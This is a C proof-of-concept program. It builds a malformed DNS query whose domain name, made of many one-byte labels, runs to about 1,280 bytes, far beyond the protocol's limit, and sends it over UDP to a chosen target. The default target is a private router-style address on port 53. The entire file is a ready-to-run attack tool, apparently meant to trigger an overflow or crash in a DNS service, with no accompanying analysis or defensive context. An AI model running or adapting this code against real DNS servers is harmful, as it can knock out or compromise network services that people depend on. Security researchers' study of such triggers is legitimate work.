#define _GNU_SOURCE
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <unistd.h>
#include <arpa/inet.h>
#include <sys/socket.h>
#include <netinet/in.h>
#include <netdb.h>
#include <errno.h>

// DNS header (12 bytes)
struct dns_header {
	uint16_t id; // Query ID
	uint16_t flags; // Flags
	uint16_t qdcount; // Questions
	uint16_t ancount; // Answers
	uint16_t nscount; // Authority RRs
	uint16_t arcount; // Additional RRs
} __packed;

int build_long_domain(unsigned char *buf, size_t buf_size)
{
	const char *label = "a";
	size_t total = 0;
	size_t label_len = strlen(label);

	while (total + 1 + label_len + 1 <=
	       buf_size) { // +1 for len byte, +1 for final \0
		if (label_len > 63)
			break; // DNS label max 63
		if (total + 1 + label_len >= 1024 + 256)
			break; // stop after ~1280

		buf[total] = (unsigned char)label_len;
		memcpy(buf + total + 1, label, label_len);
		total += 1 + label_len;
	}

	buf[total] = 0; // end of domain name
	return total + 1;
}

int main(int argc, char *argv[])
{
	const char *target_ip = "192.168.9.1";
	int target_port = 53;

	if (argc >= 2)
		target_ip = argv[1];
	if (argc >= 3)
		target_port = atoi(argv[2]);

	int sockfd = socket(AF_INET, SOCK_DGRAM, IPPROTO_UDP);

	if (sockfd < 0) {
		perror("socket");
		exit(EXIT_FAILURE);
	}

	struct sockaddr_in dst_addr = { 0 };

	dst_addr.sin_family = AF_INET;
	dst_addr.sin_port = htons(target_port);
	if (inet_pton(AF_INET, target_ip, &dst_addr.sin_addr) <= 0) {
		fprintf(stderr, "Invalid IP: %s\n", target_ip);
		exit(EXIT_FAILURE);
	}

	unsigned char packet[1500] = { 0 };
	struct dns_header *hdr = (struct dns_header *)packet;

	hdr->id = htons(0x1234);
	hdr->flags = htons(0x0100); // standard query
	hdr->qdcount = htons(1);
	hdr->ancount = 0;
	hdr->nscount = 0;
	hdr->arcount = 0;

	int domain_len =
		build_long_domain(packet + 12, sizeof(packet) - 12 - 4);
	if (domain_len <= 0) {
		fprintf(stderr, "Failed to build domain\n");
		exit(EXIT_FAILURE);
	}

	unsigned char *qtype_class = packet + 12 + domain_len;

	qtype_class[0] = 0x00;
	qtype_class[1] = 0x01; // A record
	qtype_class[2] = 0x00;
	qtype_class[3] = 0x01; // IN class

	int total_len = 12 + domain_len + 4;

	printf("[*] Constructed DNS query with domain length: %d bytes\n",
	       domain_len);
	printf("[*] Total DNS payload size: %d bytes (>1024 expected)\n",
	       total_len);
	printf("[*] Sending to %s:%d...\n", target_ip, target_port);

	ssize_t sent = sendto(sockfd, packet, total_len, 0,
			      (struct sockaddr *)&dst_addr, sizeof(dst_addr));

	if (sent < 0)
		perror("sendto");
	else
		printf("[+] Sent %zd bytes\n", sent);

	close(sockfd);
	return 0;
}
